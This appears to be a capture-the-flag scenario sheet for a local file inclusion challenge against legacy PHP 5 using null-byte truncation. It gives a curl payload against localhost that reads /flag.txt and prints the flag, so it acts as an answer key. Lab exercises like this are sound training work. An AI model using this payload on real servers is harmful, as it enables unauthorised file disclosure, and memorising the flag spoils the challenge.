# Scenario 088 — LFI with null-byte truncation (legacy PHP 5)

**Port:** 8088 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** LFI-NULL

`curl 'http://localhost:8088/?file=/flag.txt%00'`.

## Flag
`FLAG{aa794ce6264f42295ef6ad09ae5740d7}`
